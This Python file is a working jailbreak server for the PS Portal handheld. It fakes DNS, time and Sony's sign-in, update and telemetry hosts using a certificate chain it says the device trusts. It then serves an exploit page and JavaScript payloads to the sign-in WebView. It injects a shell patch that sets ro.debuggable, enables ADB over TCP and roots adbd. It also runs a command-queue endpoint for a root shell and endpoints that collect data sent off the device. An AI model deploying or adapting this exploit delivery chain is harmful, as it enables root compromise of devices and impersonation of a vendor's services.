#!/usr/bin/env python3
r"""
pspp_server.py — PS Portal jailbreak server for a computer (port of the ESP32
appliance; tested on macOS).

One process provides the whole fake network for the Portal:

  UDP :53   DNS — every A query -> gateway IP (--all), or only the faked hosts
  UDP :123  SNTP — replies with real current time (the Portal's network
            screens stall without an answer)
  TCP :80   HTTP dispatcher
  TCP :443  HTTPS dispatcher, certs/server.pem chain + certs/leaf_key.pem
            (eMudhra intermediate -> emSign ECC Root CA - G3, trusted by Portal)

Dispatch:
  dwc.dl.playstation.net              -> JWT on /info.json, else 403
  telemetry-web.api.playstation.com   -> 200 {"status":"OK"}
  ca.account.sony.com                 -> the exploit page on the sign-in start
                                        (--signin page, the default), else 400
                                        invalid_grant (--signin refuse, the
                                        project's original answer)
  connectivitycheck.* / generate_204  -> 204
  <gateway ip>                        -> plaintext status page, /launcher.apk
  www.playstation.com                 -> exploit page + assets (serve_www/ under
                                        --root, else next to this script)
  anything else                       -> 204

Why --signin page: the Portal's sign-in is a WebView that loads
ca.account.sony.com/api/authz/v3/oauth/authorize. A Portal whose Settings only
offer "Update System Software" after sign-in can never reach the update page,
so the sign-in WebView gets the exploit page itself.

Differences from qLiteOut's copy of this file:
  * --signin page|refuse: what the sign-in start gets (see above).
  * --www <dir>: serve exploit assets from a staged directory instead of
    serve_www/ or 7_3_0_WIP/.
  * --adb-root: inject the guarded ro.debuggable=1 build_prop patch before
    the adbd re-arm in served root_adb.js (default off).
  * --adbkey <file>: inject this ADB public key into served
    root_adb_payload.js (replaces the embedded or placeholder key).
  * --launcher-apk: serves the launcher on /launcher.apk (the ESP32 build
    keeps it in a flash partition; rc.sh on the Portal downloads it over
    HTTP from the gateway).
  * --http-port/--https-port/--dns-port/--ntp-port, so the server can be
    tested without admin rights on unprivileged ports.
  * runtime files (access.log, exfil_*.bin, ...) go to run/ instead of the
    script directory.
  * hardcoded exploit gateway URLs (192.168.137.1 / 192.168.4.1) in served
    root_adb.js are rewritten to --gw, matching this server's gateway.
  * Sockets are bound before the service loops start, so a port that is
    already in use stops the server with a clear message instead of leaving
    DNS silently dead. TCP SO_REUSEADDR is set before binding (the original
    set it after, so a quick restart failed with "address already in use").

Usage (sudo for the ports below 1024; --root defaults to the repository root):
  sudo python3 -I pspp_server.py --gw <this computer's address on the Portal's
        network> --all [--launcher-apk <path to vulcan-launcher.apk>]
  sudo python3 -I pspp_server.py --gw <IP> --all --www build/www_fw73 \
        --adb-root --adbkey ~/.android/adbkey.pub
"""

import argparse, http.server, os, re, shutil, socket, socketserver, ssl, struct, sys, threading, time

HERE = os.path.dirname(os.path.abspath(__file__))
RUN_DIR = os.path.join(HERE, "run")   # access.log, exfil_*.bin, cmd_output.txt

PROBE_HOSTS = {
    "connectivitycheck.gstatic.com",
    "connectivitycheck.android.com",
    "connectivitycheck.gstatic.cn",
    "clients3.google.com",
}
# Hosts our cert covers / our dispatcher fakes. Everything else in DNS
# forwards upstream so the Portal sees REAL internet (selective mode).
INTERCEPT_HOSTS = {
    "dwc.dl.playstation.net",
    "www.playstation.com",
}
CHEAP_PATHS = {"/_beacon", "/_hb", "/_report", "/favicon.ico"}
ASSET_SUFFIXES = (".js", ".css", ".json", ".wasm", ".png", ".webp", ".svg", ".txt")
TELEMETRY_OK = b'{"status":"OK"}'
CMD_FILE = os.path.join(RUN_DIR, "cmd_queue.txt")
SSO_REFUSED = (b'{"error":"invalid_grant","error_description":"Invalid refresh '
               b'token","error_code":4159,"error_uri":"https://auth.api.'
               b'sonyentertainmentnetwork.com/openapi/docs"}')

def log(msg):
    print(f"[{time.strftime('%H:%M:%S')}] {msg}", flush=True)

_ADB_KEY_RE = re.compile(r'(adbPubKey:\s*")[^"]*(")')
_DEBUGGABLE_PATCH_JS = (
    '          "F=/dev/__properties__/u:object_r:build_prop:s0",\n'
    '          "O=$(grep -a -b -o ro.debuggable $F | head -1 | cut -d: -f1)",\n'
    "          \"case $O in ''|*[!0-9]*) O=0;; esac\",\n"
    '          "if [ $O -gt 100 ] && [ \\"$(dd if=$F bs=1 skip=$((O-92)) count=1 2>/dev/null)\\" = 0 ]; then printf 1 | dd of=$F bs=1 seek=$((O-92)) conv=notrunc 2>/dev/null; fi",\n'
)
_REARM_COMMENT = '          "# Re-arm adbd AFTER the ro.debuggable=1 patch (if any)",\n'
_REARM_WITHOUT_ROOT = '          "echo -n u:r:adbd:s0>/proc/self/attr/current;setprop service.adb.tcp.port 5555",\n'
_REARM_WITH_ROOT = '          "echo -n u:r:adbd:s0>/proc/self/attr/current;setprop service.adb.tcp.port 5555;setprop service.adb.root 1",\n'

def read_adbkey(path):
    with open(os.path.expanduser(path), "r", encoding="utf-8") as f:
        parts = f.read().strip().split()
    if not parts:
        raise ValueError(f"ADB public key file is empty: {path}")
    return f"{parts[0]} adb@host"

def transform_root_adb_payload(data, adbkey=None):
    if not adbkey:
        return data
    text = data.decode("utf-8")
    text, n = _ADB_KEY_RE.subn(
        lambda m: m.group(1) + adbkey + m.group(2), text, count=1)
    if n != 1:
        raise ValueError("adbPubKey field not found in root_adb_payload.js")
    return text.encode("utf-8")

def transform_root_adb(data, gw_ip, adb_root=False):
    text = data.decode("utf-8").replace("\r\n", "\n")
    # Point hardcoded diagnostic/launcher URLs at this server's gateway.
    text = text.replace("192.168.137.1", gw_ip).replace("192.168.4.1", gw_ip)
    if adb_root:
        already_patched = ("grep -a -b -o ro.debuggable" in text or
                           "grep -abom1 ro.debuggable" in text)
        if not already_patched:
            if _REARM_COMMENT in text:
                text = text.replace(_REARM_COMMENT,
                                    _DEBUGGABLE_PATCH_JS + _REARM_COMMENT, 1)
            elif _REARM_WITHOUT_ROOT in text:
                text = text.replace(_REARM_WITHOUT_ROOT,
                                    _DEBUGGABLE_PATCH_JS + _REARM_WITH_ROOT, 1)
            elif _REARM_WITH_ROOT in text:
                text = text.replace(_REARM_WITH_ROOT,
                                    _DEBUGGABLE_PATCH_JS + _REARM_WITH_ROOT, 1)
            else:
                raise ValueError("cannot inject --adb-root: unsupported root_adb.js re-arm layout")
    return text.encode("utf-8")

class ReuseTCPServer(socketserver.ThreadingTCPServer):
    # Class attributes, so they apply when the constructor binds the socket.
    allow_reuse_address = True
    daemon_threads = True

# ---------------------------------------------------------------- DNS :53 --
def dns_qname_qtype(pkt):
    i = 12
    labels = []
    while i < len(pkt):
        l = pkt[i]
        if l == 0:
            i += 1
            break
        if l & 0xC0:
            return None, -1
        labels.append(pkt[i + 1:i + 1 + l].decode(errors="replace").lower())
        i += 1 + l
    if i + 4 > len(pkt):
        return None, -1
    return ".".join(labels), (pkt[i] << 8) | pkt[i + 1]

def dns_reply(pkt, gw_bytes):
    qtype = (pkt[-2] << 8) | 0  # placeholder, real parse below
    name, qt = dns_qname_qtype(pkt)
    if name is None:
        return None, None
    resp = bytearray()
    resp += pkt[:2]                       # ID
    resp += bytes([(pkt[2] & 0x01) | 0x80, 0x80])  # QR + RD echo + RA, NOERROR
    resp += b"\x00\x01"                    # QDCOUNT
    answers = 1 if qt == 1 else 0
    resp += bytes([0, answers, 0, 0, 0, 0])
    # echo question verbatim
    i = 12
    while pkt[i] != 0:
        i += 1 + pkt[i]
    qend = i + 1 + 4
    resp += pkt[12:qend]
    if answers:
        resp += b"\xc0\x0c"                # name ptr
        resp += b"\x00\x01\x00\x01"        # A IN
        resp += b"\x00\x00\x01\x2c"        # TTL 300
        resp += b"\x00\x04" + gw_bytes
    return bytes(resp), name

def os_resolve(pkt, name):
    """Answer via the OS resolver (getaddrinfo) — works on networks where
    raw UDP:53 upstream is filtered. Synthesizes A/AAAA records."""
    name, qt = dns_qname_qtype(pkt)
    if name is None or name.endswith(".local") or name.endswith(".mshome.net") \
            or name.endswith(".in-addr.arpa"):
        # don't wait on resolver timeouts for junk names
        resp = bytearray(pkt[:2])
        resp += bytes([(pkt[2] & 0x01) | 0x80, 0x83])  # QR + NXDOMAIN
        resp += b"\x00\x01\x00\x00\x00\x00\x00\x00"
        i = 12
        while pkt[i] != 0:
            i += 1 + pkt[i]
        resp += pkt[12:i + 5]
        return bytes(resp)

    addrs = []
    fam = socket.AF_INET if qt == 1 else socket.AF_INET6 if qt == 28 else 0
    if fam:
        try:
            for r in socket.getaddrinfo(name, None, fam, socket.SOCK_STREAM):
                addrs.append(r[4][0])
        except Exception:
            pass
    addrs = list(dict.fromkeys(addrs))[:4]

    resp = bytearray()
    resp += pkt[:2]
    resp += bytes([(pkt[2] & 0x01) | 0x80, 0x80 if addrs else 0x83])
    resp += b"\x00\x01"
    resp += bytes([0, len(addrs), 0, 0, 0, 0])
    i = 12
    while pkt[i] != 0:
        i += 1 + pkt[i]
    resp += pkt[12:i + 5]
    for a in addrs:
        resp += b"\xc0\x0c"
        if qt == 1:
            resp += b"\x00\x01\x00\x01\x00\x00\x01\x2c\x00\x04"
            resp += socket.inet_aton(a)
        else:
            resp += b"\x00\x1c\x00\x01\x00\x00\x01\x2c\x00\x10"
            resp += socket.inet_pton(socket.AF_INET6, a)
    return bytes(resp)


def run_dns(s, gw_ip, upstream, redirect_all):
    gw = socket.inet_aton(gw_ip)
    mode = "ALL" if redirect_all else "selective"
    log(f"DNS  {s.getsockname()[0]}:{s.getsockname()[1]}  mode={mode} ->{gw_ip}")
    while True:
        try:
            pkt, peer = s.recvfrom(512)
        except Exception:
            continue
        name, _ = dns_qname_qtype(pkt)
        hit = redirect_all or (name is not None and any(
            name == h or name.endswith("." + h) for h in INTERCEPT_HOSTS))
        if hit:
            resp, _ = dns_reply(pkt, gw)
            if resp:
                s.sendto(resp, peer)
                log(f"DNS  {name or '?'} -> {gw_ip}  ({peer[0]})")
            continue
        # passthrough via the OS resolver — raw UDP:53 upstreams are dead on
        # this network (Comcast blocks/filter; OS uses IPv6 DNS/DoH instead)
        try:
            resp = os_resolve(pkt, name)
            if resp:
                s.sendto(resp, peer)
                log(f"DNS  ok {name or '?'}  ({peer[0]})")
        except Exception:
            continue

# ---------------------------------------------------------------- NTP :123 -
NTP_EPOCH_1900 = 2208988800  # seconds 1900->1970

def run_ntp(s):
    a = s.getsockname()
    log(f"NTP  {a[0]}:{a[1]}  real-time SNTP")
    while True:
        try:
            req, peer = s.recvfrom(512)
        except Exception:
            continue
        if len(req) < 48 or (req[0] & 0x07) != 3:
            continue
        now = int(time.time()) + NTP_EPOCH_1900
        resp = bytearray(48)
        resp[0] = 0x24          # LI=0 VN=4 mode=4
        resp[1] = 2             # stratum
        resp[2] = req[2]
        resp[3] = 0xDA
        struct.pack_into(">I", resp, 8, 100)
        struct.pack_into(">I", resp, 16, now)
        resp[32:36] = req[40:44]            # originate = client transmit
        struct.pack_into(">I", resp, 36, now)
        struct.pack_into(">I", resp, 40, now)
        s.sendto(bytes(resp), peer)
        log(f"NTP  reply -> {peer[0]}")

# ------------------------------------------------------------- HTTP/HTTPS --
def make_handler(www_dir, jwt_bytes, gw_ip, pup_file=None, launcher_apk=None, signin="page",
                 overrides=None):
    page_files = {
        "/":                      ("index.html", "text/html; charset=utf-8"),
        "/v8prim.js":             ("v8prim.js", "application/javascript; charset=utf-8"),
        "/root_adb_payload.js":   ("root_adb_payload.js", "application/javascript; charset=utf-8"),
        "/root_adb.js":           ("root_adb.js", "application/javascript; charset=utf-8"),
        "/root_ui.js":            ("root_ui.js", "application/javascript; charset=utf-8"),
    }

    class H(http.server.BaseHTTPRequestHandler):
        protocol_version = "HTTP/1.1"
        timeout = 60            # drop idle keep-alive connections

        def _host(self):
            h = self.headers.get("Host", "").lower().rstrip(".")
            return h.split(":")[0] if not h.startswith("[") else h

        def _path(self):
            p = self.path.split("?")[0].split("#")[0]
            return p or "/"

        def _send(self, code, body=b"", ctype=None, extra=None):
            self.send_response(code)
            if ctype:
                self.send_header("Content-Type", ctype)
            self.send_header("Content-Length", str(len(body)))
            self.send_header("Cache-Control", "no-store, max-age=0")
            if extra:
                for k, v in extra.items():
                    self.send_header(k, v)
            self.end_headers()
            if self.command != "HEAD" and body:
                self.wfile.write(body)

        def _drain(self):
            try:
                n = int(self.headers.get("Content-Length", "0"))
            except ValueError:
                return
            while n > 0:
                chunk = self.rfile.read(min(n, 4096))
                if not chunk:
                    break
                n -= len(chunk)

        def _serve_page(self, path, fn):
            fpath = os.path.join(www_dir, fn[0])
            data = overrides.get(fn[0]) if overrides else None
            if data is None:
                if not os.path.exists(fpath):
                    self._send(404)
                    return
                data = open(fpath, "rb").read()
            if fn[0] == "index.html":
                data = data.replace(b"{{CLIENT}}",
                                    self.client_address[0].encode())
            log(f"    -> page {fn[0]} ({len(data)}B)")
            self._send(200, data, fn[1])

        def _dispatch(self):
            host, path = self._host(), self._path()
            log(f"HTTP {self.client_address[0]} {self.command} {host}{path}")
            with open(os.path.join(RUN_DIR, "access.log"), "a", encoding="utf-8") as _al:
                _al.write(f"{time.strftime('%H:%M:%S')} {self.client_address[0]} {self.command} {host}{self.path}\n")

            if path == "/cmd":
                if self.command == "GET":
                    cmd = ""
                    try:
                        if os.path.exists(CMD_FILE):
                            with open(CMD_FILE, "r", encoding="utf-8", errors="replace") as f:
                                lines = f.readlines()
                            if lines:
                                cmd = lines[0].strip()
                                with open(CMD_FILE, "w", encoding="utf-8") as f:
                                    f.writelines(lines[1:])
                    except Exception:
                        pass
                    self._send(200, cmd.encode(), "text/plain")
                    if cmd:
                        log(f"    CMD-> {cmd[:200]}")
                else:
                    n = int(self.headers.get("Content-Length", "0") or 0)
                    body = self.rfile.read(n) if n else b""
                    log(f"    CMD<- {body[:3000]!r}")
                    try:
                        open(os.path.join(RUN_DIR, "cmd_output.txt"), "ab").write(body + b"\n---\n")
                    except Exception:
                        pass
                    self._send(200)
                return

            if path.startswith("/rb") or path.startswith("/ua"):
                n = int(self.headers.get("Content-Length", "0") or 0)
                body = self.rfile.read(n) if n else b""
                log(f"    EXFIL {path} {len(body)}B: {body[:3000]!r}")
                try:
                    open(os.path.join(RUN_DIR, "exfil_" + path.strip("/").replace("/", "_") + ".bin"), "ab").write(body)
                except Exception:
                    pass
                self._send(200)
                return

            if path == "/launcher.apk" and launcher_apk:
                # The root shell rc.sh on the Portal fetches the launcher over
                # plain HTTP from the gateway (ESP32: flash partition).
                if os.path.isfile(launcher_apk):
                    size = os.path.getsize(launcher_apk)
                    log(f"    -> launcher.apk ({size} bytes)")
                    self.send_response(200)
                    self.send_header("Content-Type", "application/octet-stream")
                    self.send_header("Content-Length", str(size))
                    self.send_header("Cache-Control", "no-store")
                    self.end_headers()
                    if self.command != "HEAD":
                        with open(launcher_apk, "rb") as lf:
                            shutil.copyfileobj(lf, self.wfile)
                else:
                    log(f"    -> launcher.apk not found: {launcher_apk}")
                    self._send(404)
                return

            if host == "dwc.dl.playstation.net":
                if path.endswith("/info.json"):
                    log("    -> update manifest JWT")
                    self._send(200, jwt_bytes, "application/json")
                elif path.endswith(".pup"):
                    pup_path = pup_file
                    if pup_path and os.path.isfile(pup_path):
                        fsize = os.path.getsize(pup_path)
                        log(f"    -> serving PUP {pup_path} ({fsize} bytes)")
                        self.send_response(200)
                        self.send_header("Content-Type", "application/octet-stream")
                        self.send_header("Content-Length", str(fsize))
                        self.end_headers()
                        with open(pup_path, "rb") as pf:
                            while True:
                                chunk = pf.read(65536)
                                if not chunk:
                                    break
                                self.wfile.write(chunk)
                    else:
                        log(f"    -> PUP not found: {pup_path}")
                        self._send(404)
                else:
                    log("    -> update host 403")
                    self._send(403)
                return

            if host == "telemetry-web.api.playstation.com":
                self._drain()
                self._send(200, TELEMETRY_OK, "application/json")
                return

            if host == "ca.account.sony.com":
                # In "page" mode the sign-in WebView (and the scripts the
                # exploit page pulls in) is answered with the exploit page.
                fn = page_files.get(path)
                if signin == "page" and self.command in ("GET", "HEAD") and (
                        path.startswith("/api/authz/v3/oauth/authorize") or fn):
                    self._serve_page(path, fn or page_files["/"])
                    return
                self._drain()
                self._send(400, SSO_REFUSED, "application/json")
                return

            if host in PROBE_HOSTS:
                self._send(204)
                return

            if host == gw_ip:
                body = (f"PS Portal jailbreak server\n"
                        f"Serving www.playstation.com exploit assets\n"
                        f"ADB: connect <portal-ip>:5555 after Jailbreak\n").encode()
                self._send(200, body, "text/plain; charset=utf-8")
                return

            if host == "www.playstation.com":
                if path in CHEAP_PATHS or path.startswith("/_report"):
                    from urllib.parse import urlparse, parse_qs
                    q = parse_qs(urlparse(self.path).query)
                    body = self.rfile.read(int(self.headers.get("Content-Length", "0") or 0)) if self.command == "POST" else b""
                    log(f"    REPORT t={q.get('t',['?'])[0]} m={q.get('m',['?'])[0][:400]} body={body[:200]!r}")
                    self._send(204)
                    return
                fn = page_files.get(path)
                if fn is None:
                    if path.endswith(ASSET_SUFFIXES):
                        self._send(404)
                        return
                    fn = page_files["/"]
                self._serve_page(path, fn)
                return

            if path.startswith("/generate_204") or path.startswith("/gen_204"):
                self._send(204)
                return

            self._send(204)

        do_GET = do_HEAD = do_POST = do_PUT = do_DELETE = _dispatch

        def log_message(self, *a):
            pass

    return H

def main():
    ap = argparse.ArgumentParser(description=__doc__,
                                 formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--root", default=os.path.dirname(HERE))
    ap.add_argument("--gw", default="192.168.137.1", help="IP DNS answers point to (hotspot gateway)")
    ap.add_argument("--dns-bind", default="0.0.0.0")
    ap.add_argument("--bind", default="0.0.0.0")
    ap.add_argument("--dns-port", type=int, default=53)
    ap.add_argument("--ntp-port", type=int, default=123)
    ap.add_argument("--http-port", type=int, default=80)
    ap.add_argument("--https-port", type=int, default=443)
    ap.add_argument("--no-dns", action="store_true")
    ap.add_argument("--no-ntp", action="store_true")
    ap.add_argument("--upstream", default="75.75.75.75")
    ap.add_argument("--all", action="store_true",
                    help="answer every A query with --gw (isolated mode)")
    ap.add_argument("--pup", default=None, help="PUP file to serve for firmware downloads")
    ap.add_argument("--launcher-apk", default=None,
                    help="APK served on http://<gw>/launcher.apk")
    ap.add_argument("--signin", choices=("page", "refuse"), default="page",
                    help="what the Portal's sign-in WebView gets: the exploit "
                         "page (default) or the project's original error JSON")
    ap.add_argument("--www", default=None,
                    help="directory with exploit web assets (default: "
                         "serve_www/ under --root, else 7_3_0_WIP/)")
    ap.add_argument("--adb-root", action="store_true",
                    help="inject the guarded ro.debuggable=1 patch before the "
                         "adbd re-arm in served root_adb.js (default off)")
    ap.add_argument("--adbkey", default=None,
                    help="ADB public key file injected into served "
                         "root_adb_payload.js (replaces embedded/placeholder key)")
    args = ap.parse_args()

    os.makedirs(RUN_DIR, exist_ok=True)

    if args.www:
        www_dir = os.path.abspath(os.path.expanduser(args.www))
    else:
        www_dir = os.path.join(args.root, "serve_www")
        if not os.path.isdir(www_dir):
            # The original repo keeps the assets directly in 7_3_0_WIP/.
            if os.path.isfile(os.path.join(HERE, "index.html")):
                www_dir = HERE

    def _find(rel):
        p = os.path.join(args.root, rel)
        if os.path.isfile(p):
            return p
        return os.path.join(os.path.dirname(HERE), rel)

    jwt_path = _find(os.path.join("payloads", "info.json.jwt"))
    cert_path = _find(os.path.join("certs", "server.pem"))
    key_path = _find(os.path.join("certs", "leaf_key.pem"))
    for p, what in ((jwt_path, "update manifest"), (cert_path, "certificate"),
                    (key_path, "certificate key")):
        if not os.path.isfile(p):
            sys.exit(f"missing {what}: {p}")
    if not all(os.path.isfile(os.path.join(www_dir, f)) for f in
               ("index.html", "v8prim.js", "root_adb.js", "root_adb_payload.js", "root_ui.js")):
        sys.exit(f"exploit page files missing in {www_dir}")
    if args.launcher_apk and not os.path.isfile(args.launcher_apk):
        log(f"WARNING: launcher APK not found: {args.launcher_apk} (/launcher.apk will 404)")

    overrides = {}
    try:
        adbkey_str = read_adbkey(args.adbkey) if args.adbkey else None
        with open(os.path.join(www_dir, "root_adb_payload.js"), "rb") as f:
            payload_data = f.read()
        overrides["root_adb_payload.js"] = transform_root_adb_payload(payload_data, adbkey_str)
        with open(os.path.join(www_dir, "root_adb.js"), "rb") as f:
            root_adb_data = f.read()
        overrides["root_adb.js"] = transform_root_adb(root_adb_data, args.gw, args.adb_root)
    except (OSError, ValueError) as e:
        sys.exit(f"asset preparation failed: {e}")
    if args.adbkey:
        log(f"adbkey: injected public key from {args.adbkey}")
    elif b"__ADB_PUB_KEY__" in overrides["root_adb_payload.js"]:
        log("WARNING: root_adb_payload.js contains __ADB_PUB_KEY__; pass --adbkey to inject your key")
    if args.adb_root:
        log("adb-root: ro.debuggable=1 patch injected into served root_adb.js")

    jwt_bytes = open(jwt_path, "rb").read()
    log(f"www={www_dir}  jwt={len(jwt_bytes)}B  cert={cert_path}")

    # Bind everything up front so a taken port stops the server with a clear
    # error instead of leaving one service silently dead.
    if not args.no_dns:
        for bip in args.dns_bind.split(","):
            bip = bip.strip()
            ds = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            # A host hotspot (Windows ICS, macOS Internet Sharing) runs its
            # own DNS service on the gateway address. Two sockets can share
            # a port only when both opt in, and the one bound last (this
            # one) then receives the queries.
            ds.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            try:
                ds.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEPORT, 1)
            except OSError:
                pass
            try:
                ds.bind((bip, args.dns_port))
            except OSError as e:
                sys.exit(f"cannot listen for DNS on {bip} UDP {args.dns_port}: {e}")
            threading.Thread(target=run_dns,
                             args=(ds, args.gw, args.upstream, args.all),
                             daemon=True).start()
    if not args.no_ntp:
        ns = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        try:
            ns.bind((args.bind, args.ntp_port))
        except OSError as e:
            sys.exit(f"cannot listen for NTP on {args.bind} UDP {args.ntp_port}: {e}")
        threading.Thread(target=run_ntp, args=(ns,), daemon=True).start()

    if args.pup:
        log(f"PUP={args.pup} ({os.path.getsize(args.pup)} bytes)")
    handler = make_handler(www_dir, jwt_bytes, args.gw, pup_file=args.pup,
                           launcher_apk=args.launcher_apk, signin=args.signin,
                           overrides=overrides)
    log(f"sign-in page: {'exploit page (unlock the Portal to see it)' if args.signin == 'page' else 'refused, as in the original project'}")

    try:
        httpd = ReuseTCPServer((args.bind, args.http_port), handler)
        log(f"HTTP {args.bind}:{args.http_port}")

        ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
        ctx.load_cert_chain(cert_path, key_path)
        raw = ReuseTCPServer((args.bind, args.https_port), handler)
        raw.socket = ctx.wrap_socket(raw.socket, server_side=True)
    except OSError as e:
        sys.exit(f"cannot listen on TCP {args.http_port}/{args.https_port}: {e}")
    threading.Thread(target=raw.serve_forever, daemon=True).start()
    log(f"HTTPS {args.bind}:{args.https_port} (trusted chain -> emSign ECC Root CA - G3)")
    log("READY — on the Portal: unlock it (the sign-in page shows the Jailbreak button), or Settings > System > System Software > Update System Software > View details")

    httpd.serve_forever()

if __name__ == "__main__":
    main()
